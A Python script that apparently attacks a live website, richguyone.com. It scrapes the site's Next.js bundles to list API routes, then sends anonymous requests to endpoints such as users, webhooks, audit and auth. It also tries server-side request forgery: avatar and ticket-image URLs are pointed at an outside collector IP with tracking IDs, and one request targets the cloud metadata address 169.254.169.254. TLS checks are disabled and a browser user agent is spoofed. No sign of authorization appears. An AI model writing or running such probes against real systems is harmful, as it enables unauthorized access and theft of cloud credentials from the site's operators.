#!/usr/bin/env python3
import json, time, urllib.request, urllib.error, ssl, re

ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
HUB = "http://176.53.158.34"
RG = "https://richguyone.com"

def call(method, url, headers=None, body=None, timeout=25, maxb=2000000):
    h = {"User-Agent": UA, "Accept": "*/*", "Connection": "close"}
    if headers: h.update(headers)
    data = None
    if body is not None:
        data = body.encode() if isinstance(body, str) else body
        h.setdefault("Content-Type", "application/json")
    req = urllib.request.Request(url, data=data, headers=h, method=method)
    t = time.time()
    try:
        r = urllib.request.urlopen(req, timeout=timeout, context=ctx)
        b = r.read(maxb); code = r.status
    except urllib.error.HTTPError as e:
        code = e.code
        try: b = e.read(maxb)
        except Exception: b = b""
    except Exception as e:
        return {"code": 0, "dt": round(time.time()-t,2), "body": str(e)[:160], "url": url}
    return {"code": code, "dt": round(time.time()-t,2), "body": b.decode("utf-8","replace"), "url": url}

CHUNKS = ["/_next/static/chunks/4bd1b696-8cd12253b448cc13.js","/_next/static/chunks/3794-7f7b4709fc32c932.js","/_next/static/chunks/main-app-8fadc8baa1860d4a.js","/_next/static/chunks/2982-968db332395e86a1.js","/_next/static/chunks/3550-a6a95925dfc339ae.js","/_next/static/chunks/9906-4e5fee9ca3eec492.js","/_next/static/chunks/app/page-5c6665e8ae5caeed.js","/_next/static/chunks/app/layout-b903423088bb92be.js"]

alljs = ""
for s in CHUNKS:
    c = call("GET", RG + s, None, None, 25)
    if c["code"] == 200: alljs += "\n/*=== " + s + " */\n" + c["body"]
print("JS_LEN", len(alljs), flush=True)

# all api( call sites
calls = sorted(set(re.findall(r"api\([`'\"]([^`'\"]{1,120})[`'\"]", alljs)))
print("APICALLS " + json.dumps(calls[:200]), flush=True)
for kw in ("/api/avatar", "/api/tickets", "/api/chat", "/api/portal", "/api/antigravity", "/api/upload-control", "/api/presence", "/api/supply-tasks", "taskId"):
    n = 0
    for mm in re.finditer(re.escape(kw), alljs):
        if n >= 4: break
        a = max(0, mm.start()-200); b = min(len(alljs), mm.start()+260)
        print("CTX " + kw + " :: " + alljs[a:b].replace("\n", " "), flush=True)
        n += 1

# anonymous probes
probes = [
    ("P_ann", "GET", RG + "/api/announcement/latest", None, None),
    ("P_avatar", "GET", RG + "/api/avatar", None, None),
    ("P_avatar_u", "GET", RG + "/api/avatar?url=" + HUB + "/api/x/245569-av", None, None),
    ("P_avatar_u2", "GET", RG + "/api/avatar?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F", None, None),
    ("P_tpub", "GET", RG + "/api/tickets/public", None, None),
    ("P_timg", "GET", RG + "/api/tickets/public/image?url=" + HUB + "/api/x/245569-ti", None, None),
    ("P_chat", "GET", RG + "/api/chat", None, None),
    ("P_portal", "GET", RG + "/api/portal", None, None),
    ("P_anti", "GET", RG + "/api/antigravity", None, None),
    ("P_uc", "GET", RG + "/api/upload-control", None, None),
    ("P_pres", "GET", RG + "/api/presence", None, None),
    ("P_supply", "GET", RG + "/api/supply-tasks", None, None),
    ("P_tasks", "GET", RG + "/api/tasks", None, None),
    ("P_tchan", "GET", RG + "/api/task-channels", None, None),
    ("P_users", "GET", RG + "/api/users", None, None),
    ("P_hooks", "GET", RG + "/api/webhooks", None, None),
    ("P_auth", "GET", RG + "/api/auth", None, None),
    ("P_audit", "GET", RG + "/api/audit", None, None),
    ("P_usage", "GET", RG + "/api/supplier-usage-logs", None, None),
]
for tag, m, u, hd, b in probes:
    x = call(m, u, hd, b, 20)
    print(tag, x["code"], x["dt"], (x["body"][:260].replace("\n", " ") if x["body"] else ""), flush=True)
    time.sleep(0.5)

# POST probes on anonymous candidates
for tag, path, payload in [
    ("PT_img", "/api/tickets/public/image", {"url": HUB + "/api/x/245569-tpi"}),
    ("PT_avatar", "/api/avatar", {"url": HUB + "/api/x/245569-avp"}),
    ("PT_chat", "/api/chat", {"message": "hi"}),
]:
    x = call("POST", RG + path, {"Origin": "https://richguyone.com", "Referer": "https://richguyone.com/"}, json.dumps(payload), 20)
    print(tag, x["code"], x["dt"], (x["body"][:260].replace("\n", " ") if x["body"] else ""), flush=True)
    time.sleep(0.5)

print("DONE3", flush=True)
